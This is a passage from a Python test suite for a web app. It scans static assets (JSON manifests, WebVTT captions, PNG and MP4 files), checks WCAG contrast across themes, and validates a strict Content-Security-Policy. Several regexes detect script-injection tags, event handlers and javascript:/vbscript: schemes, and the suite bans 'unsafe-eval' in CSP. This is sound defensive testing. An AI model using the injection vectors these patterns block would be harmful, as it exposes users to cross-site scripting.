            for q_m in _CSS_QUOTED_STR_RE.finditer(body):
                q_inner = q_m.group(1) if q_m.group(1) is not None else (q_m.group(2) or "")
                raw_u = _decode_css_escapes(q_inner)
                tag = _classify_css_url_violation(raw_u)
                if tag is not None:
                    violations.append(
                        f"{rel_path}: [{tag}] matched {q_m.group(0)!r}"
                    )

    return violations


def scan_json_manifest(rel_path: str, raw_json: str) -> list[str]:
    """Scans a JSON or `.webmanifest` file for valid syntax, safe URLs, and boundary rules."""
    violations = _scan_boundary_leaks(rel_path, raw_json)
    try:
        parsed = json.loads(raw_json)
    except json.JSONDecodeError as exc:
        violations.append(f"{rel_path}: invalid JSON ({exc})")
        return violations

    if not isinstance(parsed, dict):
        violations.append(f"{rel_path}: top-level JSON value must be an object")
    if re.search(r"javascript\s*:|vbscript\s*:", raw_json, re.IGNORECASE):
        violations.append(f"{rel_path}: unsafe script scheme inside JSON manifest")
    for label, pattern in JS_RAW_AND_CODE_PATTERNS:
        if pattern.search(raw_json):
            violations.append(f"{rel_path}: [{label}] inside JSON manifest")
    return violations


_UNSAFE_VTT_RE = re.compile(
    r"<\s*(?:script|iframe|object|embed|img|svg|video|audio|link|style|meta|base|form|input)\b"
    r"|\bon[a-z]+\s*="
    r"|(?:javascript|vbscript|data|file)\s*:",
    re.IGNORECASE,
)

_VTT_STRICT_TIMING_RE = re.compile(
    r"^(?:(\d{2,}):)?([0-5]\d):([0-5]\d\.\d{3})\s+-->\s+(?:(\d{2,}):)?([0-5]\d):([0-5]\d\.\d{3})(?:\s+.*)?$"
)


def _vtt_hms_to_seconds(hh: str | None, mm: str, ss_ms: str) -> float:
    return (int(hh) if hh is not None else 0) * 3600.0 + int(mm) * 60.0 + float(ss_ms)


def scan_vtt_captions(rel_path: str, raw_vtt: str) -> list[str]:
    """Scans a UTF-8 WebVTT file for W3C header/cue grammar, monotonic timing, safe markup, and boundary rules."""
    violations = _scan_boundary_leaks(rel_path, raw_vtt)
    if raw_vtt.startswith("\ufeff"):
        violations.append(f"{rel_path}: WebVTT file must not start with a UTF-8 BOM")

    normalized = raw_vtt.removeprefix("\ufeff").replace("\r\n", "\n").replace("\r", "\n")
    lines = normalized.split("\n")
    first = lines[0] if lines else ""
    if not (first == "WEBVTT" or first.startswith(("WEBVTT ", "WEBVTT\t"))):
        violations.append(f"{rel_path}: WebVTT file must start with WEBVTT header")
    elif len(lines) < 2 or lines[1] != "":
        violations.append(
            f"{rel_path}: WebVTT header line must be followed immediately by a blank line"
        )

    blocks = re.split(r"\n{2,}", normalized.strip())
    valid_cue_count = 0
    prev_start_sec = -1.0
    prev_end_sec = -1.0

    for block in blocks[1:]:
        block_lines = [ln for ln in block.split("\n")]
        if not block_lines:
            continue
        head = block_lines[0].strip()
        if head == "NOTE" or head.startswith(("NOTE ", "NOTE\t")):
            continue
        if head in ("STYLE", "REGION") or head.startswith(("STYLE ", "REGION ")):
            violations.append(f"{rel_path}: disallowed {head.split()[0]} block inside WebVTT")
            continue

        timing_idx = 0 if "-->" in block_lines[0] else (1 if len(block_lines) >= 2 and "-->" in block_lines[1] else -1)
        if timing_idx < 0:
            violations.append(f"{rel_path}: non-cue block missing '-->' timing line: {head!r}")
            continue

        timing_line = block_lines[timing_idx].strip()
        m = _VTT_STRICT_TIMING_RE.match(timing_line)
        if m is None:
            violations.append(f"{rel_path}: invalid W3C WebVTT cue timing {timing_line!r}")
            continue

        start_sec = _vtt_hms_to_seconds(m.group(1), m.group(2), m.group(3))
        end_sec = _vtt_hms_to_seconds(m.group(4), m.group(5), m.group(6))
        if end_sec <= start_sec:
            violations.append(
                f"{rel_path}: WebVTT cue end ({end_sec:.3f}s) must exceed start ({start_sec:.3f}s)"
            )
        if start_sec < prev_start_sec or start_sec < prev_end_sec - 1e-6:
            violations.append(
                f"{rel_path}: non-monotonic WebVTT cue at {start_sec:.3f}s after {prev_end_sec:.3f}s"
            )
        prev_start_sec = max(prev_start_sec, start_sec)
        prev_end_sec = max(prev_end_sec, end_sec)

        payload_lines = [ln.strip() for ln in block_lines[timing_idx + 1 :] if ln.strip()]
        if not payload_lines:
            violations.append(f"{rel_path}: empty WebVTT cue payload for {timing_line!r}")
            continue
        valid_cue_count += 1

    if valid_cue_count < 1:
        violations.append(f"{rel_path}: WebVTT file must contain at least 1 valid timed cue")

    if _UNSAFE_VTT_RE.search(raw_vtt):
        violations.append(f"{rel_path}: unsafe HTML tag, event handler, or scheme inside WebVTT")
    for label, pattern in JS_RAW_AND_CODE_PATTERNS:
        if pattern.search(raw_vtt):
            violations.append(f"{rel_path}: [{label}] inside WebVTT")
    return violations


def scan_text_asset(
    rel_path: str,
    content: str,
    *,
    enforce_html_shell: bool = True,
) -> list[str]:
    """Dispatches static security scanning based on file suffix."""
    suffix = Path(rel_path).suffix.lower()
    if suffix == ".html":
        return scan_html_document(rel_path, content, enforce_shell=enforce_html_shell)
    if suffix in (".js", ".mjs"):
        return scan_js_module(rel_path, content)
    if suffix == ".css":
        return scan_css_stylesheet(rel_path, content)
    if suffix in (".json", ".webmanifest"):
        return scan_json_manifest(rel_path, content)
    if suffix == ".vtt":
        return scan_vtt_captions(rel_path, content)
    return [f"{rel_path}: unsupported text suffix {suffix!r}"]


def validate_rgba_png_bytes(
    name: str,
    data: bytes,
    expected_size: tuple[int, int] | None = None,
) -> list[str]:
    """Validates binary RFC 2083 PNG signature, 8-bit RGBA IHDR, chunk CRCs, and scanlines."""
    errors: list[str] = []
    if len(data) < 33 or data[:8] != PNG_SIGNATURE:
        return [f"{name}: invalid 8-byte PNG signature"]

    pos = 8
    chunk_types: list[bytes] = []
    idat_stream = bytearray()
    width = height = bit_depth = color_type = interlace = -1

    while pos < len(data):
        if pos + 8 > len(data):
            errors.append(f"{name}: truncated PNG chunk header at offset {pos}")
            return errors
        length, ctype = struct.unpack(">I4s", data[pos : pos + 8])
        end_payload = pos + 8 + length
        if end_payload + 4 > len(data):
            errors.append(f"{name}: truncated PNG chunk payload for {ctype!r}")
            return errors
        payload = data[pos + 8 : end_payload]
        (expected_crc,) = struct.unpack(">I", data[end_payload : end_payload + 4])
        actual_crc = zlib.crc32(ctype + payload) & 0xFFFFFFFF
        if actual_crc != expected_crc:
            errors.append(f"{name}: CRC32 mismatch in chunk {ctype!r}")
        chunk_types.append(ctype)

        if ctype == b"IHDR":
            if length != 13:
                errors.append(f"{name}: invalid IHDR length {length}")
            else:
                (
                    width,
                    height,
                    bit_depth,
                    color_type,
                    compression,
                    filter_method,
                    interlace,
                ) = struct.unpack(">IIBBBBB", payload)
                if compression != 0 or filter_method != 0 or interlace not in (0, 1):
                    errors.append(f"{name}: invalid IHDR compression/filter/interlace")
        elif ctype == b"IDAT":
            idat_stream.extend(payload)

        pos = end_payload + 4

    if not chunk_types or chunk_types[0] != b"IHDR":
        errors.append(f"{name}: first chunk must be IHDR")
    if not chunk_types or chunk_types[-1] != b"IEND":
        errors.append(f"{name}: final chunk must be IEND")
    if bit_depth != 8 or color_type != 6:
        errors.append(
            f"{name}: expected 8-bit RGBA (bit_depth=8, color_type=6), "
            f"got bit_depth={bit_depth}, color_type={color_type}"
        )
    if expected_size is not None and (width, height) != expected_size:
        errors.append(
            f"{name}: expected dimensions {expected_size[0]}x{expected_size[1]}, "
            f"got {width}x{height}"
        )

    if not idat_stream:
        errors.append(f"{name}: missing IDAT image payload")
    else:
        try:
            decompressed = zlib.decompress(bytes(idat_stream))
            if interlace == 0 and width > 0 and height > 0:
                expected_raw_bytes = height * (1 + width * 4)
                if len(decompressed) != expected_raw_bytes:
                    errors.append(
                        f"{name}: expected {expected_raw_bytes} RGBA scanline bytes, "
                        f"got {len(decompressed)}"
                    )
        except zlib.error as exc:
            errors.append(f"{name}: corrupt zlib IDAT stream ({exc})")

    return errors


def validate_mp4_bytes(name: str, data: bytes) -> list[str]:
    """Validates ISO-BMFF MP4 `ftyp` header, full top-level box structure, `moov < mdat` fast-start, and `<= 5 MB` cap."""
    if len(data) < 16 or data[4:8] != b"ftyp":
        return [f"{name}: invalid ISO-BMFF MP4 ftyp header"]
    errors: list[str] = []
    (ftyp_size,) = struct.unpack(">I", data[:4])
    if ftyp_size < 16 or ftyp_size > len(data):
        errors.append(f"{name}: invalid ISO-BMFF ftyp box length {ftyp_size}")
    if len(data) > MAX_MP4_BYTES:
        errors.append(f"{name}: MP4 exceeds 5 MB cap ({len(data)} bytes)")

    pos = 0
    moov_offset = -1
    mdat_offset = -1
    while pos < len(data):
        if pos + 8 > len(data):
            errors.append(f"{name}: truncated ISO-BMFF box header at offset {pos}")
            break
        box_size, box_type = struct.unpack(">I4s", data[pos : pos + 8])
        header_len = 8
        if box_size == 1:
            if pos + 16 > len(data):
                errors.append(f"{name}: truncated 64-bit ISO-BMFF box header at offset {pos}")
                break
            (box_size,) = struct.unpack(">Q", data[pos + 8 : pos + 16])
            header_len = 16
        elif box_size == 0:
            box_size = len(data) - pos

        if box_size < header_len or pos + box_size > len(data):
            errors.append(
                f"{name}: invalid or truncated ISO-BMFF {box_type!r} box size {box_size} at offset {pos}"
            )
            break

        if box_type == b"moov" and moov_offset < 0:
            moov_offset = pos
        elif box_type == b"mdat" and mdat_offset < 0:
            mdat_offset = pos
        pos += box_size

    if moov_offset < 0:
        errors.append(f"{name}: missing required top-level ISO-BMFF moov box")
    if mdat_offset < 0:
        errors.append(f"{name}: missing required top-level ISO-BMFF mdat box")
    if moov_offset >= 0 and mdat_offset >= 0 and moov_offset >= mdat_offset:
        errors.append(
            f"{name}: MP4 lacks +faststart ordering (moov at {moov_offset} >= mdat at {mdat_offset})"
        )
    return errors


def scan_static_directory(static_root: Path) -> list[str]:
    """Recursively audits every file in `static_root` with zero unscanned suffixes allowed."""
    if not static_root.is_dir():
        return [f"Missing static directory: {static_root}"]

    violations: list[str] = []
    expected_png_dims = {
        **{name: (w, h) for name, w, h in EXPECTED_PNG_ICONS},
        EXPECTED_MEDIA_POSTER_PNG[0]: (
            EXPECTED_MEDIA_POSTER_PNG[1],
            EXPECTED_MEDIA_POSTER_PNG[2],
        ),
    }
    files = sorted(p for p in static_root.rglob("*") if p.is_file())
    if not files:
        return [f"No files found in {static_root}"]

    for file_path in files:
        rel = file_path.relative_to(static_root).as_posix()
        suffix = file_path.suffix.lower()
        if suffix in SCANNABLE_TEXT_SUFFIXES:
            text = file_path.read_text(encoding="utf-8")
            violations.extend(scan_text_asset(rel, text))
        elif suffix in ALLOWED_BINARY_SUFFIXES:
            raw_bytes = file_path.read_bytes()
            if suffix == ".png":
                dims = expected_png_dims.get(file_path.name)
                violations.extend(validate_rgba_png_bytes(rel, raw_bytes, dims))
            elif suffix == ".mp4":
                violations.extend(validate_mp4_bytes(rel, raw_bytes))
            else:
                violations.append(f"{rel}: unhandled binary extension {suffix!r}")
        else:
            violations.append(f"{rel}: unexpected unscanned file extension {suffix!r}")

    return violations


def expand_hex_color(raw: str) -> str | None:
    """Normalizes `#RGB` or `#RRGGBB` strings to uppercase `#RRGGBB`."""
    cleaned = raw.strip()
    if not HEX_COLOR_RE.match(cleaned):
        return None
    if len(cleaned) == 4:
        return f"#{cleaned[1] * 2}{cleaned[2] * 2}{cleaned[3] * 2}".upper()
    return cleaned.upper()


def srgb_relative_luminance(hex_color: str) -> float:
    """Computes WCAG 2.1 relative luminance for a hex color."""
    norm = expand_hex_color(hex_color)
    if norm is None:
        raise ValueError(f"Invalid hex color: {hex_color!r}")
    channels = [int(norm[idx : idx + 2], 16) / 255.0 for idx in (1, 3, 5)]
    linear = [
        c / 12.92 if c <= 0.04045 else ((c + 0.055) / 1.055) ** 2.4 for c in channels
    ]
    return 0.2126 * linear[0] + 0.7152 * linear[1] + 0.0722 * linear[2]


def wcag_contrast_ratio(hex_fg: str, hex_bg: str) -> float:
    """Computes WCAG 2.1 contrast ratio `(L1 + 0.05) / (L2 + 0.05)`."""
    lum_fg = srgb_relative_luminance(hex_fg)
    lum_bg = srgb_relative_luminance(hex_bg)
    lighter = max(lum_fg, lum_bg)
    darker = min(lum_fg, lum_bg)
    return (lighter + 0.05) / (darker + 0.05)


def _iter_css_blocks(css_body: str) -> list[tuple[str, str]]:
    blocks: list[tuple[str, str]] = []
    pos = 0
    total = len(css_body)
    while pos < total:
        open_brace = css_body.find("{", pos)
        if open_brace == -1:
            break
        selector = css_body[pos:open_brace].strip()
        depth = 1
        cursor = open_brace + 1
        while cursor < total and depth > 0:
            if css_body[cursor] == "{":
                depth += 1
            elif css_body[cursor] == "}":
                depth -= 1
            cursor += 1
        blocks.append((selector, css_body[open_brace + 1 : cursor - 1]))
        pos = cursor
    return blocks


def _strip_css_not_clauses(selector: str) -> str:
    out: list[str] = []
    pos = 0
    lowered = selector.lower()
    total = len(selector)
    while pos < total:
        idx = lowered.find(":not(", pos)
        if idx == -1:
            out.append(selector[pos:])
            break
        out.append(selector[pos:idx])
        depth = 1
        cursor = idx + 5
        while cursor < total and depth > 0:
            if selector[cursor] == "(":
                depth += 1
            elif selector[cursor] == ")":
                depth -= 1
            cursor += 1
        pos = cursor
    return "".join(out).strip()


def _resolve_css_variables(raw_vars: dict[str, str]) -> dict[str, str]:
    resolved = dict(raw_vars)
    var_ref_re = re.compile(r"var\(\s*(--[a-zA-Z0-9_-]+)\s*(?:,\s*([^)]+))?\)")
    for _ in range(8):
        changed = False
        for key, val in list(resolved.items()):
            def _sub(match: re.Match[str], current_key: str = key) -> str:
                ref = match.group(1)
                fallback = match.group(2)
                if ref in resolved and ref != current_key:
                    return resolved[ref]
                return fallback.strip() if fallback is not None else match.group(0)

            next_val = var_ref_re.sub(_sub, val).strip()
            if next_val != val:
                resolved[key] = next_val
                changed = True
        if not changed:
            break
    return resolved


def extract_three_theme_palettes(
    tokens_css_text: str,
) -> tuple[dict[str, dict[str, str]], dict[str, dict[str, str]]]:
    """Extracts `(resolved_palettes, raw_block_declarations)` for all 3 theme blocks."""
    cleaned = _strip_css_comments(tokens_css_text)
    light_raw: dict[str, str] = {}
    explicit_dark_raw: dict[str, str] = {}
    system_dark_raw: dict[str, str] = {}

    for selector, body in _iter_css_blocks(cleaned):
        norm_sel = re.sub(r"\s+", " ", selector).strip()
        sel_lower = norm_sel.lower()

        if sel_lower.startswith("@media"):
            if (
                re.search(r"prefers-color-scheme\s*:\s*dark", sel_lower)
                and "prefers-reduced-motion" not in sel_lower
            ):
                for inner_sel, inner_body in _iter_css_blocks(body):
                    decls = {
                        m.group(1): m.group(2).strip()
                        for m in CSS_VAR_DECL_RE.finditer(inner_body)
                    }
                    for part in inner_sel.split(","):
                        positive = re.sub(
                            r"\s+",
                            " ",
                            _strip_css_not_clauses(part.strip().lower()),
                        ).strip()
                        if (
                            'data-theme="system"' in positive
                            or "data-theme='system'" in positive
                            or positive in (":root", "html")
                        ):
                            system_dark_raw.update(decls)
            continue

        decls = {m.group(1): m.group(2).strip() for m in CSS_VAR_DECL_RE.finditer(body)}
        if not decls:
            continue

        for part in norm_sel.split(","):
            positive = re.sub(
                r"\s+",
                " ",
                _strip_css_not_clauses(part.strip().lower()),
            ).strip()
            if not positive or "data-motion" in positive:
                continue
            if 'data-theme="dark"' in positive or "data-theme='dark'" in positive:
                explicit_dark_raw.update(decls)
            elif (
                'data-theme="light"' in positive
                or "data-theme='light'" in positive
                or positive in (":root", "html")
            ):
                light_raw.update(decls)

    resolved_palettes = {
        "light": _resolve_css_variables(light_raw),
        "explicit_dark": _resolve_css_variables({**light_raw, **explicit_dark_raw}),
        "system_dark": _resolve_css_variables({**light_raw, **system_dark_raw}),
    }
    raw_blocks = {
        "light": light_raw,
        "explicit_dark": explicit_dark_raw,
        "system_dark": system_dark_raw,
    }
    return resolved_palettes, raw_blocks


def audit_palette_wcag_contrast(theme_name: str, palette: dict[str, str]) -> list[str]:
    """Verifies `>= 4.5:1` text/badge contrast and `>= 3.0:1` UI contrast for a palette."""
    failures: list[str] = []

    for fg_token in WCAG_TEXT_TOKENS:
        fg_hex = expand_hex_color(palette.get(fg_token, ""))
        if fg_hex is None:
            failures.append(f"{theme_name}: missing or non-hex token {fg_token}")
            continue
        for bg_token in WCAG_SURFACE_TOKENS:
            bg_hex = expand_hex_color(palette.get(bg_token, ""))
            if bg_hex is None:
                failures.append(f"{theme_name}: missing or non-hex surface {bg_token}")
                continue
            ratio = wcag_contrast_ratio(fg_hex, bg_hex)
            if ratio < 4.5:
                failures.append(
                    f"{theme_name}: {fg_token} ({fg_hex}) on {bg_token} ({bg_hex}) "
                    f"= {ratio:.2f}:1 (< 4.5:1)"
                )

    for fg_token, bg_token in WCAG_EXPLICIT_BADGE_PAIRS:
        fg_hex = expand_hex_color(palette.get(fg_token, ""))
        bg_hex = expand_hex_color(palette.get(bg_token, ""))
        if fg_hex is None or bg_hex is None:
            failures.append(f"{theme_name}: missing badge pair {fg_token} / {bg_token}")
            continue
        ratio = wcag_contrast_ratio(fg_hex, bg_hex)
        if ratio < 4.5:
            failures.append(
                f"{theme_name}: pair {fg_token} ({fg_hex}) on {bg_token} ({bg_hex}) "
                f"= {ratio:.2f}:1 (< 4.5:1)"
            )

    for ui_token in WCAG_UI_CONTROL_TOKENS:
        ui_hex = expand_hex_color(palette.get(ui_token, ""))
        if ui_hex is None:
            failures.append(f"{theme_name}: missing UI control token {ui_token}")
            continue
        for bg_token in WCAG_UI_CONTROL_SURFACES:
            bg_hex = expand_hex_color(palette.get(bg_token, ""))
            if bg_hex is None:
                failures.append(f"{theme_name}: missing UI surface token {bg_token}")
                continue
            ratio = wcag_contrast_ratio(ui_hex, bg_hex)
            if ratio < 3.0:
                failures.append(
                    f"{theme_name}: UI token {ui_token} ({ui_hex}) on {bg_token} "
                    f"({bg_hex}) = {ratio:.2f}:1 (< 3.0:1)"
                )

    return failures


def validate_csp_header(csp_value: str) -> list[str]:
    """Parses a `Content-Security-Policy` header and enforces strict `'self'` / `'none'`."""
    if not csp_value or not csp_value.strip(" \t\r\n\f"):
        return ["Missing Content-Security-Policy header"]

    errors: list[str] = []
    bad_char = re.search(r"[^\t\x20-\x7e]", csp_value)
    if bad_char is not None:
        errors.append(
            f"Non-printable or non-ASCII character {bad_char.group(0)!r} in CSP header (W3C CSP3 §6.1)"
        )

    lowered = csp_value.lower()
    for banned_token in (
        "'unsafe-inline'",
        "'unsafe-eval'",
        "'wasm-unsafe-eval'",
        "unsafe-inline",
        "unsafe-eval",
    ):
        if banned_token in lowered:
            errors.append(f"Forbidden CSP token {banned_token!r} present")

    if "," in csp_value:
        errors.append("Multiple comma-separated CSP policies are not permitted")

    directives: dict[str, list[str]] = {}
    for raw_part in csp_value.split(";"):
        part = raw_part.strip(" \t\r\n\f")
        if not part:
            continue
        tokens = [tok for tok in re.split(r"[ \t\r\n\f]+", part) if tok]
        name = tokens[0].lower()
        if name in directives:
            errors.append(
                f"Duplicate CSP directive {name!r} (W3C CSP3 §6.1 first-directive-wins)"
            )
        directives.setdefault(name, tokens[1:])

    exact_self_directives = (
        "default-src",
        "script-src",
        "style-src",
        "media-src",
        "connect-src",
        "manifest-src",
        "worker-src",
        "base-uri",
    )
    for d_name in exact_self_directives:
        if directives.get(d_name) != ["'self'"]:
            errors.append(
                f"Expected {d_name} == [\"'self'\"], got {directives.get(d_name)!r}"
            )

    for self_data_directive in ("img-src", "font-src"):
        if directives.get(self_data_directive) != ["'self'", "data:"]:
            errors.append(
                f"Expected {self_data_directive} == [\"'self'\", 'data:'], "
                f"got {directives.get(self_data_directive)!r}"
            )

    for none_directive in ("object-src", "frame-ancestors"):
        if directives.get(none_directive) != ["'none'"]:
            errors.append(
                f"Expected {none_directive} == [\"'none'\"], "
                f"got {directives.get(none_directive)!r}"
            )

    allowed_form_actions = {"'self'", "https://accounts.google.com"}
    form_action = directives.get("form-action", [])
    if (
        "'self'" not in form_action
        or len(form_action) != len(set(form_action))
        or not (set(form_action) <= allowed_form_actions)
    ):
        errors.append(
            "Expected form-action subset of {'self', 'https://accounts.google.com'} "
            f"including 'self', got {form_action!r}"
        )

    allowed_directives = {
        *exact_self_directives,
        "img-src",
        "font-src",
        "object-src",
        "frame-ancestors",
        "form-action",
    }
    unexpected_directives = sorted(set(directives) - allowed_directives)
    if unexpected_directives:
        errors.append(f"Unexpected CSP directives: {unexpected_directives!r}")

    for d_name, d_tokens in directives.items():
        if any(
            tok == "*" or tok.lower() == "http:" or tok.lower().startswith("http://")
            for tok in d_tokens
        ):
            errors.append(
                f"Wildcard or cleartext http: source in {d_name}: {d_tokens!r}"
            )

    return errors


def _extract_sw_precache_urls(sw_source: str) -> list[str]:
    stripped = strip_js_comments(sw_source)
    match = re.search(r"\bSTATIC_ASSETS\s*=\s*\[(.*?)\]\s*;", stripped, re.DOTALL)
    assert match is not None, "Could not locate STATIC_ASSETS array in static/sw.js"
    return re.findall(r"""['"]([^'"]+)['"]""", match.group(1))


def _precache_url_to_static_rel(url_path: str) -> str:
    if url_path == "/":
        return "index.html"
    if url_path in ("/prototype.html", "/manifest.webmanifest"):
        return url_path.lstrip("/")
    if url_path.startswith("/static/"):
        return url_path.removeprefix("/static/")
    return url_path.lstrip("/")


def _craft_minimal_png(
    *,
    width: int = 4,
    height: int = 4,
    bit_depth: int = 8,
    color_type: int = 6,
    corrupt_crc: bool = False,
) -> bytes:
    channels_by_color_type = {0: 1, 2: 3, 4: 2, 6: 4}
    channels = channels_by_color_type[color_type]

    def _chunk(ctype: bytes, payload: bytes, *, bad_crc: bool = False) -> bytes:
        crc = zlib.crc32(ctype + payload) & 0xFFFFFFFF
        if bad_crc:
            crc ^= 0x0000FFFF
        return (
            struct.pack(">I4s", len(payload), ctype)
            + payload
            + struct.pack(">I", crc)
        )

    ihdr = struct.pack(">IIBBBBB", width, height, bit_depth, color_type, 0, 0, 0)
    raw_scanlines = (b"\x00" + (b"\x2f\x66\xd0\xff"[:channels] * width)) * height
    idat = zlib.compress(raw_scanlines)
    return (
        PNG_SIGNATURE
        + _chunk(b"IHDR", ihdr)
        + _chunk(b"IDAT", idat, bad_crc=corrupt_crc)
        + _chunk(b"IEND", b"")
    )


# ===========================================================================
# 1. Exhaustive Static Security Scan Across All Files in static/
# ===========================================================================


def test_exhaustive_static_directory_inventory_and_security_scan() -> None:
    assert DEFAULT_STATIC_DIR.is_dir(), f"Missing static directory: {DEFAULT_STATIC_DIR}"

    all_files = sorted(p for p in DEFAULT_STATIC_DIR.rglob("*") if p.is_file())
    text_files = [p for p in all_files if p.suffix.lower() in SCANNABLE_TEXT_SUFFIXES]
    png_files = [
        p
        for p in all_files
        if p.suffix.lower() in ALLOWED_BINARY_SUFFIXES and p.suffix.lower() == ".png"
    ]
    mp4_files = [
        p
        for p in all_files
        if p.suffix.lower() in ALLOWED_BINARY_SUFFIXES and p.suffix.lower() == ".mp4"
    ]

    assert len(text_files) >= 30, f"Expected >= 30 text files, found {len(text_files)}"
    expected_icon_names = {name for name, _, _ in EXPECTED_PNG_ICONS}
    poster_path = DEFAULT_STATIC_DIR / "media" / EXPECTED_MEDIA_POSTER_PNG[0]
    assert poster_path.is_file(), f"Missing rendered poster PNG: {poster_path}"
    assert len(png_files) == 4, (
        f"Expected 4 PNG files (3 icons + poster), found {len(png_files)}"
    )
    assert {p.name for p in png_files} == expected_icon_names | {
        EXPECTED_MEDIA_POSTER_PNG[0]
    }
    assert len(mp4_files) == 1, f"Expected exact 1 MP4 file, found {len(mp4_files)}"
    assert (
        mp4_files[0].relative_to(DEFAULT_STATIC_DIR).as_posix()
        == "media/stride-overview-30s.mp4"
    )
    assert len(all_files) == len(text_files) + len(png_files) + len(mp4_files)

    violations = scan_static_directory(DEFAULT_STATIC_DIR)
    assert violations == [], "Static security scan failed:\n" + "\n".join(violations)

    video_dir = DEFAULT_STATIC_DIR.parent / "video"
    assert video_dir.is_dir(), f"Missing video build directory: {video_dir}"
    video_sources = [
        p
        for p in sorted(video_dir.iterdir())
        if p.is_file() and p.suffix.lower() in {".html", ".mjs", ".py"}
    ]
    assert len(video_sources) >= 3
    for src_file in video_sources:
        rel_video = src_file.relative_to(DEFAULT_STATIC_DIR.parent).as_posix()
        assert (
            _scan_boundary_leaks(rel_video, src_file.read_text(encoding="utf-8")) == []
        ), f"Boundary leak in {rel_video}"

    # Confirm safe DOM construction primitives and MemElement poison trap in dom.js
    dom_js_path = DEFAULT_STATIC_DIR / "js" / "ui" / "dom.js"
    dom_js = strip_js_comments(dom_js_path.read_text(encoding="utf-8"))
    assert "createElement(" in dom_js
    assert "createElementNS(" in dom_js
    assert "textContent" in dom_js
    assert '["inner", "HTML"].join("")' in dom_js
    assert '["outer", "HTML"].join("")' in dom_js

    # Confirm prototype.html's 7 relative asset links resolve cleanly on disk
    proto_html = (DEFAULT_STATIC_DIR / "prototype.html").read_text(encoding="utf-8")
    asset_refs = re.findall(r'\b(?:href|src)="([^"#]+)"', proto_html)
    assert len(asset_refs) == 7
    assert len(set(asset_refs)) == 7
    for ref in asset_refs:
        clean_rel = ref.removeprefix("/static/")
        resolved = (DEFAULT_STATIC_DIR / clean_rel).resolve()
        assert resolved.is_file(), f"prototype.html references missing asset {ref!r}"


# ===========================================================================
# 2. Automated WCAG 2.1 AA Contrast (Light, Explicit Dark, System Dark) & CSS
# ===========================================================================


def test_tokens_css_wcag_aa_contrast_across_light_explicit_dark_and_system_dark() -> None:
    tokens_path = DEFAULT_STATIC_DIR / "css" / "tokens.css"
    tokens_css = tokens_path.read_text(encoding="utf-8")
    palettes, raw_blocks = extract_three_theme_palettes(tokens_css)

    required_color_keys = (
        set(WCAG_SURFACE_TOKENS)
        | set(WCAG_TEXT_TOKENS)
        | set(WCAG_UI_CONTROL_TOKENS)
        | {tok for pair in WCAG_EXPLICIT_BADGE_PAIRS for tok in pair}
    )

    for theme_name in ("light", "explicit_dark", "system_dark"):
        assert raw_blocks[theme_name], f"Missing CSS declaration block for {theme_name}"
        missing_in_block = sorted(required_color_keys - set(raw_blocks[theme_name]))
        assert missing_in_block == [], (
            f"{theme_name} fails to explicitly declare tokens: {missing_in_block}"
        )
        failures = audit_palette_wcag_contrast(theme_name, palettes[theme_name])
        assert failures == [], (
            f"WCAG 2.1 AA failures in {theme_name}:\n" + "\n".join(failures)
        )

    assert srgb_relative_luminance(palettes["light"]["--bg-canvas"]) > 0.85
    assert srgb_relative_luminance(palettes["explicit_dark"]["--bg-canvas"]) < 0.03
    assert srgb_relative_luminance(palettes["system_dark"]["--bg-canvas"]) < 0.03

    for key in sorted(required_color_keys):
        assert expand_hex_color(palettes["system_dark"][key]) == expand_hex_color(
            palettes["explicit_dark"][key]
        ), f"Dark palette drift on {key}"


def test_responsive_breakpoints_tabular_nums_and_tap_target_tokens() -> None:
    css_dir = DEFAULT_STATIC_DIR / "css"
    tokens_raw = (css_dir / "tokens.css").read_text(encoding="utf-8")
    base_raw = (css_dir / "base.css").read_text(encoding="utf-8")
    components_raw = (css_dir / "components.css").read_text(encoding="utf-8")
    views_raw = (css_dir / "views.css").read_text(encoding="utf-8")

    tokens_clean = _strip_css_comments(tokens_raw)
    base_clean = _strip_css_comments(base_raw)
    components_clean = _strip_css_comments(components_raw)
    views_clean = _strip_css_comments(views_raw)

    # --tap-min >= 44px token and universal interactive floor
    tap_match = re.search(r"--tap-min\s*:\s*(\d+)px\s*;", tokens_clean)
    assert tap_match is not None, "Missing --tap-min pixel declaration in tokens.css"
    tap_min_px = int(tap_match.group(1))
    assert tap_min_px >= 44, f"Expected --tap-min >= 44px, got {tap_min_px}px"

    floor_match = re.search(
        r"([^{}]+)\{\s*min-width:\s*var\(--tap-min\);\s*min-height:\s*var\(--tap-min\);",
        components_clean,
    )
    assert floor_match is not None, "Missing universal --tap-min rule in components.css"
    floor_selectors = floor_match.group(1)
    for required_sel in (
        "button",
        "select",
        "input",
        "textarea",
        "summary",
        ".pill-btn",
        ".nav-tab",
        ".nav-plus-btn",
        ".task-check-btn",
        ".day-circle",
        ".switch-btn",
    ):
        assert required_sel in floor_selectors, f"Missing {required_sel} in tap floor"

    # Tabular numerals in CSS and HTML shells
    assert re.search(r"font-variant-numeric\s*:\s*tabular-nums", base_clean)
    assert ".tabular-nums" in base_clean
    for html_name in ("index.html", "prototype.html"):
        html_text = (DEFAULT_STATIC_DIR / html_name).read_text(encoding="utf-8")
        assert "tabular-nums" in html_text

    # Responsive 375px mobile-first baseline + 390px, 768px, and 1200px @media breakpoints
    assert "375px" in views_raw
    assert "375px" in components_raw
    assert re.search(r"overflow-x\s*:\s*clip", base_clean)
    assert re.search(r"grid-template-columns\s*:\s*minmax\(0,\s*1fr\)", views_clean)
    assert 7 * tap_min_px + 2 * 12 + 2 * 12 + 2 <= 375
    for bp_px in (390, 768, 1200):
        assert re.search(
            rf"@media\s*\(\s*min-width\s*:\s*{bp_px}px\s*\)",
            views_clean,
        ), f"Missing @media (min-width: {bp_px}px) breakpoint in views.css"

    # Non-overlapping center-docked '+' nav grid + safe-area inset + reduced motion
    assert re.search(
        r"grid-template-columns\s*:\s*repeat\(6,\s*minmax\(0,\s*1fr\)\)",
        components_clean,
    )
    assert "env(safe-area-inset-bottom" in components_clean
    assert "env(safe-area-inset-bottom" in views_clean
    assert re.search(r"@media\s*\(\s*prefers-reduced-motion\s*:\s*reduce\s*\)", tokens_clean)
    assert ':root[data-motion="off"]' in tokens_clean


# ===========================================================================
# 3. Live TestClient(create_app()) CSP, 28/28 sw.js Precache & RGBA PNG Icons
# ===========================================================================


def test_live_bff_strict_csp_28_of_28_sw_precache_and_rgba_png_icons(
    sqlite_repo: StrideRepository,
    fixed_clock: FixedClock,
) -> None:
    default_app = create_app()
    try:
        with TestClient(default_app) as default_client:
            root_res = default_client.get("/")
            assert root_res.status_code == 200
            csp_default = root_res.headers.get("content-security-policy", "")
            assert validate_csp_header(csp_default) == []
    finally:
